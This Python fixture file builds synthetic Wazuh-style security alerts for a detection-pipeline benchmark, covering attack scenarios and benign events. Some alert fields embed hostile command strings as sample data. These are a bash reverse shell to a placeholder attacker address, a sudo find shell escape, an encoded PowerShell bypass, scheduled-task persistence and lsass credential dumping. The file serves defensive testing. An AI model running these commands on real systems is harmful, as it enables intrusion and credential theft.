"""
Alert fixtures for the replay benchmark (tools/benchmark/replay_bench.py).

Two sets:

  legacy  The alerts the team used before (tools/test_all_scenarios.py), kept
          unchanged so before/after numbers compare like with like.

  lab     One Wazuh-shaped alert per proposal scenario (Table 10.1), using the
          rule IDs that deploy/wazuh/local_rules.xml and the Wazuh built-in
          rule set produce for these attacks. They are SYNTHETIC replicas of
          lab alerts: they measure PROTEGO's own processing, not Wazuh's
          detection on a real victim. Only the evaluation harness
          (tools/evaluation/harness.py) against the lab VMs measures that.

Every fixture is a function so each run gets fresh ids and timestamps.
"""

from datetime import datetime, timezone


def _now_iso():
    return datetime.now(timezone.utc).strftime("%Y-%m-%dT%H:%M:%S.%f")[:-3] + "+0000"


def _wazuh(alert_id, rule_id, level, description, agent_name, agent_ip, groups,
           data=None, extra=None):
    alert = {
        "id": alert_id,
        "timestamp": _now_iso(),
        "rule": {"id": str(rule_id), "level": level, "description": description,
                 "groups": list(groups)},
        "agent": {"id": "001" if agent_name.startswith("linux") else "002",
                  "name": agent_name, "ip": agent_ip},
        "manager": {"name": "wazuh-manager"},
        "decoder": {"name": "benchmark"},
        "data": dict(data or {}),
        "location": "benchmark",
    }
    if extra:
        alert.update(extra)
    return alert


LINUX = ("linux-victim", "192.168.56.20")
WINDOWS = ("win-victim", "192.168.56.30")


def attacker_ip(run_octet: int, index: int) -> str:
    """198.18.0.0/15 is the RFC 2544 benchmarking range: never a real host.
    One address per scenario and per run, so kill-chain correlation state from
    one scenario (or an earlier run) never leaks into another."""
    return f"198.18.{run_octet % 250}.{index}"


def legacy_set(run_id: str, run_octet: int = 0):
    """tools/test_all_scenarios.py, verbatim apart from unique ids."""
    rows = [
        ("linux_ssh_bruteforce", "T1110", 5710, "SSH brute force authentication failed", 8, "linux-victim", "10.0.0.1"),
        ("linux_port_scan", "T1046", 100200, "Port scanning detected", 5, "linux-victim", "10.0.0.2"),
        ("linux_sudo_privesc", "T1068", 5401, "Sudo privilege escalation attempt", 9, "linux-victim", "10.0.0.3"),
        ("linux_reverse_shell", "T1059", 100300, "Reverse shell command execution", 10, "linux-victim", "10.0.0.4"),
        ("linux_file_tampering", "T1565", 553, "File integrity tamper detected", 7, "linux-victim", "10.0.0.5"),
        ("linux_lateral_movement", "T1021", 100400, "Remote lateral movement detected", 8, "linux-victim", "10.0.0.6"),
        ("windows_rdp_bruteforce", "T1110", 5711, "RDP brute force authentication failed", 8, "win-victim", "10.0.0.7"),
        ("windows_powershell_abuse", "T1059.001", 100301, "Malicious powershell script execution", 9, "win-victim", "10.0.0.8"),
        ("windows_privesc", "T1068", 5402, "Windows privilege escalation attempt", 9, "win-victim", "10.0.0.9"),
        ("windows_persistence", "T1053", 100600, "Persistence via scheduled task", 7, "win-victim", "10.0.0.10"),
        ("windows_credential_dumping", "T1003", 5403, "Credential dumping via lsass access", 9, "win-victim", "10.0.0.11"),
        ("windows_data_exfil", "T1041", 100500, "Suspicious outbound data exfiltration", 8, "win-victim", "10.0.0.12"),
    ]
    out = []
    for i, (sid, tech, rule, desc, level, host, src) in enumerate(rows, start=1):
        out.append({
            "scenario_id": sid, "environment": "linux" if host.startswith("linux") else "windows",
            "expected_technique": tech, "malicious": True,
            "alert": {"id": f"{run_id}-s{i}", "timestamp": _now_iso(),
                      "rule": {"id": rule, "description": desc, "level": level},
                      "agent": {"name": host}, "data": {"srcip": src}},
        })
    return out


def lab_set(run_id: str, run_octet: int = 0):
    """One alert per Table 10.1 scenario, shaped like the lab's Wazuh output."""
    s = []
    ips = iter(range(1, 250))

    def add(sid, env, tech, alert):
        s.append({"scenario_id": sid, "environment": env, "expected_technique": tech,
                  "malicious": True, "alert": alert})

    a = attacker_ip(run_octet, next(ips))
    add("linux_ssh_bruteforce", "linux", "T1110", _wazuh(
        f"{run_id}-l1", 5763, 10,
        "sshd: brute force trying to get access to the system. Authentication failed.",
        *LINUX, ["syslog", "sshd", "authentication_failures"],
        {"srcip": a, "srcport": "51022", "dstuser": "labuser"}))
    a = attacker_ip(run_octet, next(ips))
    add("linux_port_scan", "linux", "T1046", _wazuh(
        f"{run_id}-l2", 86601, 6, "Suricata: Alert - ET SCAN Possible Nmap Scan (SYN)",
        *LINUX, ["ids", "suricata"],
        {"src_ip": a, "dest_ip": LINUX[1], "src_port": "40112", "dest_port": "22",
         "proto": "TCP", "event_type": "alert",
         "alert": {"signature": "ET SCAN Possible Nmap Scan (SYN)", "signature_id": "2009582",
                   "severity": "2", "category": "Attempted Information Leak"}}))
    add("linux_sudo_privesc", "linux", "T1068", _wazuh(
        f"{run_id}-l3", 100750, 12, "PROTEGO: sudo abuse - shell spawned as root via sudo",
        *LINUX, ["local", "attack", "sudo", "privilege_escalation"],
        {"srcuser": "labuser", "dstuser": "root", "command": "/usr/bin/find . -exec /bin/sh ;"}))
    a = attacker_ip(run_octet, next(ips))
    add("linux_reverse_shell", "linux", "T1059", _wazuh(
        f"{run_id}-l4", 100300, 12, "PROTEGO: reverse shell - interactive shell connected to a remote host",
        *LINUX, ["local", "attack", "execution"],
        {"srcip": a, "dstuser": "www-data", "command": f"bash -i >& /dev/tcp/{a}/4444 0>&1"}))
    add("linux_file_tampering", "linux", "T1565", _wazuh(
        f"{run_id}-l5", 550, 7, "Integrity checksum changed.",
        *LINUX, ["ossec", "syscheck", "syscheck_entry_modified", "syscheck_file"],
        {}, extra={"syscheck": {"path": "/etc/passwd", "event": "modified",
                                 "md5_before": "0" * 32, "md5_after": "f" * 32}}))
    a = attacker_ip(run_octet, next(ips))
    add("linux_lateral_movement", "linux", "T1021", _wazuh(
        f"{run_id}-l6", 100400, 10, "PROTEGO: remote login to a lab host from another lab host (lateral movement)",
        *LINUX, ["local", "attack", "lateral_movement", "sshd"],
        {"srcip": a, "dstuser": "labuser"}))
    a = attacker_ip(run_octet, next(ips))
    add("windows_rdp_bruteforce", "windows", "T1110", _wazuh(
        f"{run_id}-w1", 60204, 10, "Multiple Windows Logon Failures",
        *WINDOWS, ["windows", "windows_security", "authentication_failures"],
        {"win": {"eventdata": {"ipAddress": a, "targetUserName": "Administrator", "logonType": "10"},
                 "system": {"eventID": "4625"}}}))
    add("windows_powershell_abuse", "windows", "T1059.001", _wazuh(
        f"{run_id}-w2", 100301, 12, "PROTEGO: PowerShell executed with an encoded command / execution-policy bypass",
        *WINDOWS, ["local", "attack", "sysmon", "powershell"],
        {"win": {"eventdata": {"image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
                                "commandLine": "powershell.exe -nop -ep bypass -enc SQBFAFgA",
                                "user": "LAB\\labuser"},
                 "system": {"eventID": "1"}}}))
    add("windows_privesc", "windows", "T1068", _wazuh(
        f"{run_id}-w3", 100740, 12, "PROTEGO: process started as SYSTEM by a non-administrator (privilege escalation)",
        *WINDOWS, ["local", "attack", "sysmon", "privilege_escalation"],
        {"win": {"eventdata": {"image": "C:\\Users\\labuser\\AppData\\Local\\Temp\\svc.exe",
                                "user": "NT AUTHORITY\\SYSTEM", "parentUser": "LAB\\labuser"},
                 "system": {"eventID": "1"}}}))
    add("windows_persistence", "windows", "T1053", _wazuh(
        f"{run_id}-w4", 100600, 10, "PROTEGO: persistence - scheduled task created by schtasks.exe",
        *WINDOWS, ["local", "attack", "sysmon", "persistence"],
        {"win": {"eventdata": {"image": "C:\\Windows\\System32\\schtasks.exe",
                                "commandLine": "schtasks /create /sc onlogon /tn T1053 /tr cmd.exe",
                                "user": "LAB\\labuser"},
                 "system": {"eventID": "1"}}}))
    add("windows_credential_dumping", "windows", "T1003", _wazuh(
        f"{run_id}-w5", 100710, 14, "PROTEGO: credential dumping - process opened lsass.exe memory",
        *WINDOWS, ["local", "attack", "sysmon", "credential_access"],
        {"win": {"eventdata": {"sourceImage": "C:\\Users\\labuser\\procdump.exe",
                                "targetImage": "C:\\Windows\\system32\\lsass.exe",
                                "grantedAccess": "0x1fffff", "user": "LAB\\labuser"},
                 "system": {"eventID": "10"}}}))
    a = attacker_ip(run_octet, next(ips))
    add("windows_data_exfil", "windows", "T1041", _wazuh(
        f"{run_id}-w6", 100730, 10, "PROTEGO: suspicious outbound transfer - large upload to an external host",
        *WINDOWS, ["local", "attack", "sysmon", "exfiltration"],
        {"dstip": a, "dstport": "8443",
         "win": {"eventdata": {"image": "C:\\Windows\\System32\\curl.exe",
                                "destinationIp": a, "destinationPort": "8443", "user": "LAB\\labuser"},
                 "system": {"eventID": "3"}}}))
    return s


def benign_set(run_id: str, run_octet: int = 0):
    """Routine events that must NOT become incidents (precision check)."""
    b = []

    def add(sid, env, alert):
        b.append({"scenario_id": sid, "environment": env, "expected_technique": None,
                  "malicious": False, "alert": alert})

    add("benign_ssh_login", "linux", _wazuh(
        f"{run_id}-b1", 5715, 3, "sshd: authentication success.", *LINUX,
        ["syslog", "sshd", "authentication_success"], {"srcip": "192.168.56.1", "dstuser": "labuser"}))
    add("benign_sudo_once", "linux", _wazuh(
        f"{run_id}-b2", 5402, 3, "Successful sudo to ROOT executed.", *LINUX,
        ["syslog", "sudo"], {"srcuser": "labuser", "dstuser": "root", "command": "/usr/bin/apt update"}))
    add("benign_fim_tmp", "linux", _wazuh(
        f"{run_id}-b3", 550, 7, "Integrity checksum changed.", *LINUX,
        ["ossec", "syscheck"], {}, extra={"syscheck": {"path": "/var/tmp/cache.db", "event": "modified"}}))
    add("benign_package", "linux", _wazuh(
        f"{run_id}-b4", 2902, 7, "New dpkg (Debian Package) installed.", *LINUX,
        ["syslog", "dpkg", "config_changed"], {}))
    add("benign_win_logon", "windows", _wazuh(
        f"{run_id}-b5", 60106, 3, "Windows Logon Success", *WINDOWS,
        ["windows", "authentication_success"],
        {"win": {"eventdata": {"targetUserName": "labuser", "logonType": "2"}, "system": {"eventID": "4624"}}}))
    add("benign_sca", "windows", _wazuh(
        f"{run_id}-b6", 19007, 7, "CIS Microsoft Windows 10 Benchmark: Ensure 'Password history' is set",
        *WINDOWS, ["sca"], {}))
    return b


FIXTURE_SETS = {"legacy": legacy_set, "lab": lab_set}
